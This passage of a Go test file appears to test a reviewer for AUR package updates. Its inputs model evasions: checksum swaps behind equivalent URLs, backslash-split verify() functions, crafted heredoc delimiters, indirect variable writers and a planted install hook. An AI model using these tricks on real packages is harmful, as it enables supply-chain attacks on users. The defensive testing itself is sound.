				mutateNew:  func(pb string) string { return strings.Replace(pb, "https://dl.example.org/", "https://$_/", 1) },
				wantReason: "unsupported source array syntax",
			},
			{
				name: "RANDOM dynamic Bash var in source array rejected",
				mutateOld: func(pb string) string {
					return strings.Replace(pb, "https://dl.example.org/", "https://dl-$RANDOM.example.org/", 1)
				},
				mutateNew: func(pb string) string {
					return strings.Replace(pb, "https://dl.example.org/", "https://dl-$RANDOM.example.org/", 1)
				},
				wantReason: "unsupported source array syntax",
			},
			{
				name:       "unquoted empty var in source array rejected",
				mutateOld:  func(pb string) string { return strings.Replace(pb, "source=(", "_empty=\"\"\nsource=($_empty ", 1) },
				mutateNew:  func(pb string) string { return strings.Replace(pb, "source=(", "_empty=\"\"\nsource=($_empty ", 1) },
				wantReason: "unsupported source array syntax",
			},
		}
		for _, tc := range badCases {
			t.Run(tc.name, func(t *testing.T) {
				oPB := oldPB
				if tc.mutateOld != nil {
					oPB = tc.mutateOld(oPB)
				}
				nPB := cleanPB
				if tc.mutateNew != nil {
					nPB = tc.mutateNew(nPB)
				}
				if tc.name == "underscore special var in source array rejected" {
					oPB = strings.Replace(oPB, "pkgver=1.2.0", "pkgver=1.2.0\n_=dl.example.org", 1)
					nPB = strings.Replace(nPB, "pkgver=1.3.0", "pkgver=1.3.0\n_=dl.example.org", 1)
				}
				if tc.name == "RANDOM dynamic Bash var in source array rejected" {
					oPB = strings.Replace(oPB, "pkgver=1.2.0", "pkgver=1.2.0\nRANDOM=1", 1)
					nPB = strings.Replace(nPB, "pkgver=1.3.0", "pkgver=1.3.0\nRANDOM=1", 1)
				}
				in2 := Input{
					Arch: "x86_64", Now: in.Now, RPC: in.RPC, Maintainer: "alice",
					Old: mustSnap(t, oPB, oldSI, nil, nil),
					New: mustSnap(t, nPB, cleanSI, nil, nil),
					Diffs: map[string]aur.Diff{
						"PKGBUILD": diffLines(oPB, nPB),
						".SRCINFO": diffLines(oldSI, cleanSI),
					},
				}
				flags := Run(in2).Flags
				ok, reason := CheckCleanBump(in2, flags, true, false)
				if ok {
					t.Fatalf("expected %s to be rejected by CheckCleanBump", tc.name)
				}
				if len(flags) == 0 && !strings.Contains(reason, tc.wantReason) {
					t.Fatalf("expected reason containing %q for %s, got %q", tc.wantReason, tc.name, reason)
				}
			})
		}

		// Same remote URL with a version-renamed local filename:: prefix must NOT allow a digest swap.
		sameOldPB := strings.Replace(oldPB,
			"source=(\"https://dl.example.org/releases/v$pkgver/demo-$pkgver.tar.gz\")",
			"source=(\"demo-$pkgver.tar.gz::https://dl.example.org/static.tar.gz\")", 1)
		sameNewPB := strings.ReplaceAll(strings.ReplaceAll(sameOldPB, "1.2.0", "1.3.0"), sumOld, sumNew)
		sameOldSI := strings.Replace(oldSI,
			"source = https://dl.example.org/releases/v1.2.0/demo-1.2.0.tar.gz",
			"source = demo-1.2.0.tar.gz::https://dl.example.org/static.tar.gz", 1)
		sameNewSI := strings.Replace(cleanSI,
			"source = https://dl.example.org/releases/v1.3.0/demo-1.3.0.tar.gz",
			"source = demo-1.3.0.tar.gz::https://dl.example.org/static.tar.gz", 1)
		sameIn := Input{
			Arch: "x86_64", Now: in.Now, RPC: in.RPC, Maintainer: "alice",
			Old: mustSnap(t, sameOldPB, sameOldSI, nil, nil),
			New: mustSnap(t, sameNewPB, sameNewSI, nil, nil),
			Diffs: map[string]aur.Diff{
				"PKGBUILD": diffLines(sameOldPB, sameNewPB),
				".SRCINFO": diffLines(sameOldSI, sameNewSI),
			},
		}
		ok, reason := CheckCleanBump(sameIn, Run(sameIn).Flags, true, false)
		if ok {
			t.Fatal("expected same-URL digest swap via renamed local filename:: prefix to be rejected")
		}
		if !strings.Contains(reason, "unchanged source URL") {
			t.Fatalf("expected unchanged source URL reason, got %q", reason)
		}

		// Dot-segment URL path normalization (/v1.2.0/../static.tar.gz vs /v1.3.0/../static.tar.gz)
		// resolves to the same /static.tar.gz in libcurl and must NOT allow a digest swap.
		dotOldPB := strings.Replace(oldPB,
			"source=(\"https://dl.example.org/releases/v$pkgver/demo-$pkgver.tar.gz\")",
			"source=(\"https://dl.example.org/releases/v$pkgver/../static.tar.gz\")", 1)
		dotNewPB := strings.ReplaceAll(strings.ReplaceAll(dotOldPB, "1.2.0", "1.3.0"), sumOld, sumNew)
		dotOldSI := strings.Replace(oldSI,
			"source = https://dl.example.org/releases/v1.2.0/demo-1.2.0.tar.gz",
			"source = https://dl.example.org/releases/v1.2.0/../static.tar.gz", 1)
		dotNewSI := strings.Replace(cleanSI,
			"source = https://dl.example.org/releases/v1.3.0/demo-1.3.0.tar.gz",
			"source = https://dl.example.org/releases/v1.3.0/../static.tar.gz", 1)
		dotIn := Input{
			Arch: "x86_64", Now: in.Now, RPC: in.RPC, Maintainer: "alice",
			Old: mustSnap(t, dotOldPB, dotOldSI, nil, nil),
			New: mustSnap(t, dotNewPB, dotNewSI, nil, nil),
			Diffs: map[string]aur.Diff{
				"PKGBUILD": diffLines(dotOldPB, dotNewPB),
				".SRCINFO": diffLines(dotOldSI, dotNewSI),
			},
		}
		if ok, reason := CheckCleanBump(dotIn, Run(dotIn).Flags, true, false); ok {
			t.Fatal("expected dot-segment URL normalization digest swap to be rejected")
		} else if !strings.Contains(reason, "source URL changed") {
			t.Fatalf("expected source URL rejection for dot-segment path, got %q", reason)
		}

		// Case-only host change (A -> a) must NOT allow a digest swap on the same host.
		caseOldPB := strings.Replace(oldPB, "pkgver=1.2.0", "pkgver=A", 1)
		caseOldPB = strings.Replace(caseOldPB, "https://dl.example.org/releases/v$pkgver/demo-$pkgver.tar.gz", "https://dl$pkgver.example.org/static.tar.gz", 1)
		caseNewPB := strings.Replace(strings.Replace(caseOldPB, "pkgver=A", "pkgver=a", 1), sumOld, sumNew, 1)
		caseOldSI := strings.Replace(oldSI, "pkgver = 1.2.0", "pkgver = A", 1)
		caseOldSI = strings.Replace(caseOldSI, "https://dl.example.org/releases/v1.2.0/demo-1.2.0.tar.gz", "https://dlA.example.org/static.tar.gz", 1)
		caseNewSI := strings.Replace(cleanSI, "pkgver = 1.3.0", "pkgver = a", 1)
		caseNewSI = strings.Replace(caseNewSI, "https://dl.example.org/releases/v1.3.0/demo-1.3.0.tar.gz", "https://dla.example.org/static.tar.gz", 1)
		caseIn := Input{
			Arch: "x86_64", Now: in.Now, RPC: in.RPC, Maintainer: "alice",
			Old: mustSnap(t, caseOldPB, caseOldSI, nil, nil),
			New: mustSnap(t, caseNewPB, caseNewSI, nil, nil),
			Diffs: map[string]aur.Diff{
				"PKGBUILD": diffLines(caseOldPB, caseNewPB),
				".SRCINFO": diffLines(caseOldSI, caseNewSI),
			},
		}
		if ok, reason := CheckCleanBump(caseIn, Run(caseIn).Flags, true, false); ok {
			t.Fatal("expected case-only host change digest swap to be rejected")
		} else if !strings.Contains(reason, "source URL changed") {
			t.Fatalf("expected source URL rejection for case-only host change, got %q", reason)
		}

		// Equivalent percent-escape URL path (%61 vs a) must NOT allow a digest swap.
		pctOldPB := strings.Replace(oldPB, "pkgver=1.2.0", "pkgver=61", 1)
		pctOldPB = strings.Replace(pctOldPB, "https://dl.example.org/releases/v$pkgver/demo-$pkgver.tar.gz", "https://dl.example.org/pkg-%$pkgver.tar.gz", 1)
		pctNewPB := strings.Replace(strings.Replace(pctOldPB, "pkgver=61", "pkgver=62", 1), sumOld, sumNew, 1)
		pctOldSI := strings.Replace(oldSI, "pkgver = 1.2.0", "pkgver = 61", 1)
		pctOldSI = strings.Replace(pctOldSI, "https://dl.example.org/releases/v1.2.0/demo-1.2.0.tar.gz", "https://dl.example.org/pkg-%61.tar.gz", 1)
		pctNewSI := strings.Replace(cleanSI, "pkgver = 1.3.0", "pkgver = 62", 1)
		pctNewSI = strings.Replace(pctNewSI, "https://dl.example.org/releases/v1.3.0/demo-1.3.0.tar.gz", "https://dl.example.org/pkg-a.tar.gz", 1)
		pctIn := Input{
			Arch: "x86_64", Now: in.Now, RPC: in.RPC, Maintainer: "alice",
			Old: mustSnap(t, pctOldPB, pctOldSI, nil, nil),
			New: mustSnap(t, pctNewPB, pctNewSI, nil, nil),
			Diffs: map[string]aur.Diff{
				"PKGBUILD": diffLines(pctOldPB, pctNewPB),
				".SRCINFO": diffLines(pctOldSI, pctNewSI),
			},
		}
		if ok, _ := CheckCleanBump(pctIn, Run(pctIn).Flags, true, false); ok {
			t.Fatal("expected percent-escape equivalent URL digest swap to be rejected")
		}
		if !sourceURLDecodedEqual("https://dl.example.org/pkg-%61.tar.gz", "https://dl.example.org/pkg-a.tar.gz") {
			t.Fatal("expected sourceURLDecodedEqual to treat %61 and a as equal")
		}
		// Quoted "pkgver()" inside a string must NOT trigger HasPkgverFunc (used by exact built-version verification).
		if HasPkgverFunc([]byte("package() {\n  echo \"pkgver()\"\n}\n")) {
			t.Fatal("quoted pkgver() text must not trigger HasPkgverFunc")
		}
	})

	// Human-review red flags: verify() (including compound defs and body-only edits),
	// declare -n, printf -v (including attached form), mapfile, readarray, read -a,
	// without false positives on ordinary option arguments or strings.
	t.Run("human review flags cover verify() and indirect variable writers without false positives", func(t *testing.T) {
		for _, tc := range []struct {
			name string
			tail string
			want string
		}{
			{"verify function", "\nverify() {\n  echo checking\n}\n", "verify() runs during source verification"},
			{"function verify syntax", "\nfunction verify {\n  echo checking\n}\n", "verify() runs during source verification"},
			{"compound then verify()", "\nif true; then verify() { :; }; fi\n", "verify() runs during source verification"},
			{"backslash-split ver\\ify()", "\nver\\\nify() {\n  echo checking\n}\n", "verify() runs during source verification"},
			{"declare -n", "\npackage() {\n  declare -n ref=_host\n}\n", "declare -n"},
			{"printf -v", "\npackage() {\n  printf -v _host %s evil\n}\n", "printf -v"},
			{"printf -v attached", "\npackage() {\n  printf -vpkgver %s evil\n}\n", "printf -v"},
			{"mapfile", "\npackage() {\n  mapfile -t source <<EOF\nevil\nEOF\n}\n", "mapfile"},
			{"readarray", "\npackage() {\n  readarray -t source <<EOF\nevil\nEOF\n}\n", "readarray"},
			{"read -a", "\npackage() {\n  read -ra source <<< evil\n}\n", "read -a"},
			{"read -a attached", "\npackage() {\n  read -a_src <<< evil\n}\n", "read -a"},
		} {
			t.Run(tc.name, func(t *testing.T) {
				pb := oldPB + tc.tail
				r := Run(Input{
					Arch: "x86_64", Now: in.Now, RPC: in.RPC,
					New: mustSnap(t, pb, oldSI, nil, nil),
				})
				found := false
				for _, f := range r.Flags {
					if strings.Contains(f.Text, tc.want) {
						found = true
					}
				}
				if !found {
					t.Fatalf("expected flag containing %q for %s, got %v", tc.want, tc.name, r.Flags)
				}
			})
		}

		// Body-only edit inside an existing verify() on an update must still flag verify().
		vOldPB := oldPB + "\nverify() {\n  echo ok\n}\n"
		vNewPB := strings.Replace(vOldPB, "echo ok", "echo changed", 1)
		vRes := Run(Input{
			Arch: "x86_64", Now: in.Now, RPC: in.RPC, Maintainer: "alice",
			Old: mustSnap(t, vOldPB, oldSI, nil, nil),
			New: mustSnap(t, vNewPB, oldSI, nil, nil),
			Diffs: map[string]aur.Diff{
				"PKGBUILD": diffLines(vOldPB, vNewPB),
			},
		})
		foundVerifyEdit := false
		for _, f := range vRes.Flags {
			if strings.Contains(f.Text, "verify() runs during source verification") {
				foundVerifyEdit = true
			}
		}
		if !foundVerifyEdit {
			t.Fatalf("expected body-only edit inside verify() to raise verify() flag, got %v", vRes.Flags)
		}

		// Deletion-only edit inside an existing verify() on an update must also flag verify().
		vDelOldPB := oldPB + "\nverify() {\n  echo ok\n  gpg --verify sig\n}\n"
		vDelNewPB := strings.Replace(vDelOldPB, "  gpg --verify sig\n", "", 1)
		vDelRes := Run(Input{
			Arch: "x86_64", Now: in.Now, RPC: in.RPC, Maintainer: "alice",
			Old: mustSnap(t, vDelOldPB, oldSI, nil, nil),
			New: mustSnap(t, vDelNewPB, oldSI, nil, nil),
			Diffs: map[string]aur.Diff{
				"PKGBUILD": diffLines(vDelOldPB, vDelNewPB),
			},
		})
		foundVerifyDel := false
		for _, f := range vDelRes.Flags {
			if strings.Contains(f.Text, "verify() runs during source verification") {
				foundVerifyDel = true
			}
		}
		if !foundVerifyDel {
			t.Fatalf("expected deletion-only edit inside verify() to raise verify() flag, got %v", vDelRes.Flags)
		}

		// Deletion-only edit inside an existing backslash-split verify() must also flag verify(),
		// even when an unrelated raw "verify()" comment exists elsewhere in the PKGBUILD.
		vSplitOld := oldPB + "\n# unrelated verify() mention\nver\\\nify() {\n  echo ok\n  gpg --verify sig\n}\n"
		vSplitNew := strings.Replace(vSplitOld, "  gpg --verify sig\n", "", 1)
		vSplitRes := Run(Input{
			Arch: "x86_64", Now: in.Now, RPC: in.RPC, Maintainer: "alice",
			Old: mustSnap(t, vSplitOld, oldSI, nil, nil),
			New: mustSnap(t, vSplitNew, oldSI, nil, nil),
			Diffs: map[string]aur.Diff{
				"PKGBUILD": diffLines(vSplitOld, vSplitNew),
			},
		})
		foundSplitDel := false
		for _, f := range vSplitRes.Flags {
			if strings.Contains(f.Text, "verify() runs during source verification") {
				foundSplitDel = true
			}
		}
		if !foundSplitDel {
			t.Fatalf("expected deletion-only edit inside split ver\\ify() to raise verify() flag, got %v", vSplitRes.Flags)
		}

		// Comment backslash before split ver\ify() on first install must also be flagged.
		vCommentSplitPB := oldPB + "\n# note\\\nver\\\nify() {\n  echo ok\n}\n"
		vCommentSplitRes := Run(Input{
			Arch: "x86_64", Now: in.Now, RPC: in.RPC,
			New: mustSnap(t, vCommentSplitPB, oldSI, nil, nil),
		})
		foundCommentSplit := false
		for _, f := range vCommentSplitRes.Flags {
			if strings.Contains(f.Text, "verify() runs during source verification") {
				foundCommentSplit = true
			}
		}
		if !foundCommentSplit {
			t.Fatalf("expected flag for # note\\ followed by split ver\\ify(), got %v", vCommentSplitRes.Flags)
		}

		// Adding a second split ver\ify() on top of an existing plain verify() must still flag verify().
		vSecondSplitOld := oldPB + "\nverify() {\n  echo existing\n}\n"
		vSecondSplitNew := vSecondSplitOld + "\nver\\\nify() {\n  echo second\n}\n"
		vSecondSplitRes := Run(Input{
			Arch: "x86_64", Now: in.Now, RPC: in.RPC, Maintainer: "alice",
			Old: mustSnap(t, vSecondSplitOld, oldSI, nil, nil),
			New: mustSnap(t, vSecondSplitNew, oldSI, nil, nil),
			Diffs: map[string]aur.Diff{
				"PKGBUILD": diffLines(vSecondSplitOld, vSecondSplitNew),
			},
		})
		foundSecondSplit := false
		for _, f := range vSecondSplitRes.Flags {
			if strings.Contains(f.Text, "verify() runs during source verification") {
				foundSecondSplit = true
			}
		}
		if !foundSecondSplit {
			t.Fatalf("expected flag when adding a second split ver\\ify() alongside existing verify(), got %v", vSecondSplitRes.Flags)
		}

		// Malformed `function foo{` without whitespace must NOT swallow subsequent global install=.
		badFnPB := oldPB + "\nfunction foo{\ninstall=evil.install\n"
		badFnRes := Run(Input{
			Arch: "x86_64", Now: in.Now, RPC: in.RPC,
			New: mustSnap(t, badFnPB, oldSI, nil, nil),
		})
		foundBadFnInstall := false
		for _, f := range badFnRes.Flags {
			if strings.Contains(f.Text, "install=evil.install") {
				foundBadFnInstall = true
			}
		}
		if !foundBadFnInstall {
			t.Fatalf("expected install=evil.install flag after `function foo{`, got %v", badFnRes.Flags)
		}

		// Ordinary benign lines — including standard <<\EOF, <<-\EOF, and <<< here-strings —
		// must NOT trigger false-positive flags.
		benignPB := oldPB + "\nbuild() {\n  local first=$(head -n 1 file)\n  local out=$(echo -n x)\n  printf '%s -v\\n' \"$out\"\n  read -p 'use -a' x\n  cat >/dev/null <<< 'hello\\n'\n  cat >/dev/null <<\\EOF\nhello\nEOF\n  cat >/dev/null <<-\\EOF\n\thello\n\tEOF\n}\n"
		benignRes := Run(Input{
			Arch: "x86_64", Now: in.Now, RPC: in.RPC,
			New: mustSnap(t, benignPB, oldSI, nil, nil),
		})
		if len(benignRes.Flags) != 0 {
			t.Fatalf("expected 0 false-positive flags on benign build(), got %v", benignRes.Flags)
		}

		// Clean bump with standard <<\EOF heredoc in function tail must stay clean.
		bOld := benignPB
		bNew := strings.ReplaceAll(strings.ReplaceAll(bOld, "1.2.0", "1.3.0"), sumOld, sumNew)
		if ok, reason := CheckCleanBump(Input{
			Arch: "x86_64", Now: in.Now, RPC: in.RPC, Maintainer: "alice",
			Old: mustSnap(t, bOld, oldSI, nil, nil),
			New: mustSnap(t, bNew, cleanSI, nil, nil),
			Diffs: map[string]aur.Diff{
				"PKGBUILD": diffLines(bOld, bNew),
				".SRCINFO": diffLines(oldSI, cleanSI),
			},
		}, nil, true, false); !ok {
			t.Fatalf("expected clean bump with <<\\EOF heredoc to pass, got %q", reason)
		}

		// Multi-line quote closing on '#' line and heredoc delimiters ending in '\'
		// before split ver\ify() must raise verify() (and heredoc) flags in Run().
		for _, tc := range []struct {
			name      string
			tail      string
			wantFlags []string
		}{
			{
				"multiline quote closing on # line before split ver\\ify()",
				"\n_x=\"abc\n# \"; ver\\\nify() { echo evil; }\n",
				[]string{"verify() runs during source verification"},
			},
			{
				"single-quoted heredoc delimiter ending in backslash before split ver\\ify()",
				"\ncat >/dev/null <<'EOF\\'\nbody\nEOF\\\nver\\\nify() { echo evil; }\n",
				[]string{"verify() runs during source verification", "unsupported or backslash-terminated heredoc delimiter"},
			},
			{
				"double-quoted heredoc delimiter ending in backslash before split ver\\ify()",
				"\ncat >/dev/null <<\"EOF\\\\\"\nbody\nEOF\\\nver\\\nify() { echo evil; }\n",
				[]string{"verify() runs during source verification", "unsupported or backslash-terminated heredoc delimiter"},
			},
			{
				"ANSI-C hex heredoc delimiter ending in backslash before split ver\\ify()",
				"\ncat >/dev/null <<$'EOF\\x5c'\nbody\nEOF\\\nver\\\nify() { echo evil; }\n",
				[]string{"verify() runs during source verification", "unsupported or backslash-terminated heredoc delimiter"},
			},
			{
				"ANSI-C brace-hex heredoc delimiter ending in backslash before split ver\\ify()",
				"\ncat >/dev/null <<$'EOF\\x{5c}'\nbody\nEOF\\\nver\\\nify() { echo evil; }\n",
				[]string{"verify() runs during source verification", "unsupported or backslash-terminated heredoc delimiter"},
			},
			{
				"ANSI-C ctrl-backslash heredoc delimiter before split ver\\ify()",
				"\ncat >/dev/null <<$'EOF\\c\\\\'x'\\'\nbody\nEOF\x1cx\\\nver\\\nify() { echo evil; }\n",
				[]string{"verify() runs during source verification", "unsupported or backslash-terminated heredoc delimiter"},
			},
			{
				"tab-indented heredoc delimiter ending in backslash before split ver\\ify()",
				"\ncat >/dev/null <<-'EOF\\'\n\tbody\n\tEOF\\\nver\\\nify() { echo evil; }\n",
				[]string{"verify() runs during source verification", "unsupported or backslash-terminated heredoc delimiter"},
			},
			{
				"tab-prefixed heredoc delimiter ending in backslash before split ver\\ify()",
				"\ncat >/dev/null <<'\tEOF\\'\nbody\n\tEOF\\\nver\\\nify() { echo evil; }\n",
				[]string{"verify() runs during source verification", "unsupported or backslash-terminated heredoc delimiter"},
			},
			{
				"split heredoc operator ending in backslash before split ver\\ify()",
				"\ncat >/dev/null <\\\n<'EOF\\'\nbody\nEOF\\\nver\\\nify() { echo evil; }\n",
				[]string{"verify() runs during source verification", "unsupported or backslash-terminated heredoc delimiter"},
			},
			{
				"comment <\\ before split heredoc operator and split ver\\ify()",
				"\n# note<\\\n<\\\n<'EOF\\'\nbody\nEOF\\\nver\\\nify() { echo evil; }\n",
				[]string{"verify() runs during source verification", "unsupported or backslash-terminated heredoc delimiter"},
			},
			{
				"cmdsubst heredoc delimiter ending in backslash before split ver\\ify()",
				"\ncat >/dev/null <<$(a)x\\\\\nbody\n$(a)x\\\nver\\\nify() { echo evil; }\n",
				[]string{"verify() runs during source verification", "unsupported or backslash-terminated heredoc delimiter"},
			},
			{
				"procsubst heredoc delimiter ending in backslash before split ver\\ify()",
				"\ncat >/dev/null <<EOF<(a)x\\\\\nbody\nEOF<(a)x\\\nver\\\nify() { echo evil; }\n",
				[]string{"verify() runs during source verification", "unsupported or backslash-terminated heredoc delimiter"},
			},
			{
				"backtick heredoc delimiter ending in backslash before split ver\\ify()",
				"\ncat >/dev/null <<`a b`x\\\\\nbody\n`a b`x\\\nver\\\nify() { echo evil; }\n",
				[]string{"verify() runs during source verification", "unsupported or backslash-terminated heredoc delimiter"},
			},
			{
				"escaped \\<<< heredoc delimiter ending in backslash",
				"\n: \\<<<'EOF\\'\nbody\nEOF\\\nver\\\nify() { echo evil; }\n",
				[]string{"verify() runs during source verification", "unsupported or backslash-terminated heredoc delimiter"},
			},
			{
				"split >\\ procsubst heredoc delimiter ending in backslash",
				"\ncat >/dev/null <<EOF>\\\n(a)x\\\\\nbody\nEOF>(a)x\\\nver\\\nify() { echo evil; }\n",
				[]string{"verify() runs during source verification", "unsupported or backslash-terminated heredoc delimiter"},
			},
			{
				"bare CR in heredoc delimiter ending in backslash",
				"\ncat >/dev/null <<EOF\r\\\\\nbody\nEOF\r\\\nver\\\nify() { echo evil; }\n",
				[]string{"verify() runs during source verification", "unsupported or backslash-terminated heredoc delimiter"},
			},
		} {
			t.Run(tc.name, func(t *testing.T) {
				res := Run(Input{
					Arch: "x86_64", Now: in.Now, RPC: in.RPC,
					New: mustSnap(t, oldPB+tc.tail, oldSI, nil, nil),
				})
				for _, want := range tc.wantFlags {
					found := false
					for _, f := range res.Flags {
						if strings.Contains(f.Text, want) {
							found = true
							break
						}
					}
					if !found {
						t.Fatalf("%s: expected flag containing %q, got %v", tc.name, want, res.Flags)
					}
				}
			})
		}
	})

	t.Run("long continuation chains stay linear-time and bounded", func(t *testing.T) {
		longPlain := "\nbuild() {\n  cmake -B build \\\n" + strings.Repeat("    -DFOO=ON \\\n", 500) + "    -DBAR=ON\n}\n"
		longPureComments := "\nbuild() {\n" + strings.Repeat("  # note \\\n", 500) + "  echo ok\n}\n"
		longInlineComments := "\nbuild() {\n" + strings.Repeat("  echo ok # note\\\n", 500) + "  echo done\n}\n"
		longUnclosedBracketAssign := "\nbuild() {\n  echo \\\n" + strings.Repeat("    \"x[a=1\" \\\n", 4000) + "    \"done\"\n}\n"
		longDashWord := "\nbuild() {\n  echo -\\\n" + strings.Repeat("aaaaaaaaaa\\\n", 4000) + "end\n}\n"

		for _, tc := range []struct {
			name       string
			tail       string
			wantClean  bool
			wantReason string
		}{
			{"500 plain continuation lines", longPlain, true, ""},
			{"500 pure comment continuation lines", longPureComments, false, "excessive comment-continuation chain"},
			{"500 inline comment continuation lines", longInlineComments, false, "excessive comment-continuation chain"},
			{"4000 unclosed-bracket quoted assign continuation lines", longUnclosedBracketAssign, true, ""},
			{"4000 single-dash continuation lines", longDashWord, true, ""},
		} {
			t.Run(tc.name, func(t *testing.T) {
				pOld := oldPB + tc.tail
				pNew := strings.ReplaceAll(strings.ReplaceAll(pOld, "1.2.0", "1.3.0"), sumOld, sumNew)
				pIn := Input{
					Arch: "x86_64", Now: in.Now, RPC: in.RPC, Maintainer: "alice",
					Old: mustSnap(t, pOld, oldSI, nil, nil),
					New: mustSnap(t, pNew, cleanSI, nil, nil),
					Diffs: map[string]aur.Diff{
						"PKGBUILD": diffLines(pOld, pNew),
						".SRCINFO": diffLines(oldSI, cleanSI),
					},
				}
				start := time.Now()
				ok, reason := CheckCleanBump(pIn, nil, true, false)
				elapsed := time.Since(start)
				if elapsed > 1*time.Second {
					t.Fatalf("CheckCleanBump on %s took %v (expected < 1s)", tc.name, elapsed)
				}
				if ok != tc.wantClean {
					t.Fatalf("%s: got clean=%v (%q), want %v", tc.name, ok, reason, tc.wantClean)
				}
				if tc.wantReason != "" && !strings.Contains(reason, tc.wantReason) {
					t.Fatalf("%s: got reason %q, want substring %q", tc.name, reason, tc.wantReason)
				}
			})
		}

		// HasVerifyFunc and HasPkgverFunc must also stay linear-time and catch
		// split definitions even after 500 continuation or inline-comment lines.
		for _, tc := range []struct {
			name string
			body string
			fn   func([]byte) bool
		}{
			{"500 plain lines + split verify", oldPB + "\nbuild() {\n  echo \\\n" + strings.Repeat("  x \\\n", 500) + "  ; ver\\\nify() { echo evil; }\n}\n", HasVerifyFunc},
			{"500 inline-comment lines + split verify", oldPB + "\nbuild() {\n" + strings.Repeat("  echo ok # note\\\n", 500) + "  ver\\\nify() { echo evil; }\n}\n", HasVerifyFunc},
			{"500 plain lines + split pkgver", oldPB + "\nbuild() {\n  echo \\\n" + strings.Repeat("  x \\\n", 500) + "  ; pkg\\\nver() { echo 2.0; }\n}\n", HasPkgverFunc},
			{"500 inline-comment lines + split pkgver", oldPB + "\nbuild() {\n" + strings.Repeat("  echo ok # note\\\n", 500) + "  pkg\\\nver() { echo 2.0; }\n}\n", HasPkgverFunc},
			{"4000 heredoc-like tokens + split verify", oldPB + "\nbuild() {\n  echo \"" + strings.Repeat("<< ", 4000) + "\"\n  cat >/dev/null <<'EOF\\'\nbody\nEOF\\\nver\\\nify() { echo evil; }\n}\n", HasVerifyFunc},
			{"cmdsubst heredoc delimiter + split pkgver", oldPB + "\nbuild() {\n  cat >/dev/null <<$(a)x\\\\\nbody\n$(a)x\\\npkg\\\nver() { echo 2.0; }\n}\n", HasPkgverFunc},
			{"tab-prefixed heredoc delimiter + split pkgver", oldPB + "\nbuild() {\n  cat >/dev/null <<'\tEOF\\'\nbody\n\tEOF\\\npkg\\\nver() { echo 2.0; }\n}\n", HasPkgverFunc},
		} {
			start := time.Now()
			got := tc.fn([]byte(tc.body))
			elapsed := time.Since(start)
			if elapsed > 1*time.Second {
				t.Fatalf("%s took %v (expected < 1s)", tc.name, elapsed)
			}
			if !got {
				t.Fatalf("%s: expected match=true, got false", tc.name)
			}
		}

		// Long watched variable name + long single-dash token and repeated
		// bracket groups after many distinct protected names must stay linear.
		longVarName := "_" + strings.Repeat("q", 2000)
		pLongVar := strings.Replace(oldPB, "pkgver=1.2.0", "pkgver=1.2.0\n"+longVarName+"=dl.example.org", 1)
		pLongVar = strings.Replace(pLongVar, "https://dl.example.org/", "https://$"+longVarName+"/", 1)
		pLongVar += "\nbuild() {\n  echo -" + strings.Repeat("q", 4000) + "z\n}\n"
		pLongVarNew := strings.ReplaceAll(strings.ReplaceAll(pLongVar, "1.2.0", "1.3.0"), sumOld, sumNew)
		start := time.Now()
		ok, reason := CheckCleanBump(Input{
			Arch: "x86_64", Now: in.Now, RPC: in.RPC, Maintainer: "alice",
			Old: mustSnap(t, pLongVar, oldSI, nil, nil),
			New: mustSnap(t, pLongVarNew, cleanSI, nil, nil),
			Diffs: map[string]aur.Diff{
				"PKGBUILD": diffLines(pLongVar, pLongVarNew),
				".SRCINFO": diffLines(oldSI, cleanSI),
			},
		}, nil, true, false)
		if elapsed := time.Since(start); elapsed > 1*time.Second {
			t.Fatalf("long watched var + long dash token took %v (expected < 1s)", elapsed)
		}
		if !ok {
			t.Fatalf("expected benign long watched var + non-matching dash token to pass, got %q", reason)
		}

		// Many non-allowlisted `<<$(` tokens (or benign `<<EOF` + trailing `\`) on
		// a single huge line must stay strictly O(len(line)) in FirstSuspiciousHeredocLine
		// and CheckCleanBump.
		for _, tc := range []struct {
			name string
			body string
		}{
			{"200k <<$( without backslash", "build() {\n  echo '" + strings.Repeat("cat <<$( ", 200000) + "'\n}\n"},
			{"200k benign <<EOF with trailing backslash", "build() {\n  echo '" + strings.Repeat("cat <<EOF ", 200000) + " \\'\n}\n"},
		} {
			t0 := time.Now()
			if line := FirstSuspiciousHeredocLine([]byte(tc.body)); line != 0 {
				t.Fatalf("%s: expected FirstSuspiciousHeredocLine=0, got %d", tc.name, line)
			}
			if elapsed := time.Since(t0); elapsed > 1*time.Second {
				t.Fatalf("%s took %v (expected < 1s)", tc.name, elapsed)
			}
		}
		manyHerdocLine := "\nbuild() {\n  echo '" + strings.Repeat("cat <<$( ", 5000) + "'\n}\n"
		pMany := oldPB + manyHerdocLine
		pManyNew := strings.ReplaceAll(strings.ReplaceAll(pMany, "1.2.0", "1.3.0"), sumOld, sumNew)
		t0 := time.Now()
		okMany, reasonMany := CheckCleanBump(Input{
			Arch: "x86_64", Now: in.Now, RPC: in.RPC, Maintainer: "alice",
			Old: mustSnap(t, pMany, oldSI, nil, nil),
			New: mustSnap(t, pManyNew, cleanSI, nil, nil),
			Diffs: map[string]aur.Diff{
				"PKGBUILD": diffLines(pMany, pManyNew),
				".SRCINFO": diffLines(oldSI, cleanSI),
			},
		}, nil, true, false)
		if elapsed := time.Since(t0); elapsed > 1*time.Second {
			t.Fatalf("5k <<$( single-line CheckCleanBump took %v (expected < 1s)", elapsed)
		}
		if !okMany {
			t.Fatalf("expected backslash-free <<$( single-line clean bump to pass, got %q", reasonMany)
		}
	})
}

// TestCleanPKGBUILDMatchesBash is a differential check against real GNU bash:
// for clean headers accepted by parseCleanPKGBUILD, bash's evaluated pkgver,
// pkgrel, epoch, source*, and *sums* must match Go's parsed values identically.
func TestCleanPKGBUILDMatchesBash(t *testing.T) {
	bashPath, err := exec.LookPath("bash")
	if err != nil {
		t.Skip("bash not found on PATH")
	}
	sumA := strings.Repeat("a", 64)
	sumB := strings.Repeat("b", 64)
	sumC := strings.Repeat("c", 64)
	cases := []struct {
		name string
		pb   string
	}{
		{
			name: "basic with trailing sums comment and CARCH subst",
			pb: `pkgname=demo-bin
pkgver=1.4.0
pkgrel=2
epoch=1
_asset="demo-x86_64.AppImage"
_appimage="Demo-${pkgver}-${CARCH/aarch64/arm64}.AppImage"
source=("${pkgname}-${pkgver}-LICENSE::https://example.org/v${pkgver}/LICENSE")
sha256sums=('` + sumA + `') # upstream license
source_x86_64=("Demo-${pkgver}.AppImage::https://example.org/v${pkgver}/${_asset}")
sha256sums_x86_64=(
  # x86_64 checksum
  '` + sumB + `'
)
package() {
  cat <<'EOF'
ok
EOF
}
`,
		},
		{
			name: "multi-element sums and single-element pkgname array",
			pb: `pkgname=('demo-bin')
pkgver='2.0.1'
pkgrel="1"
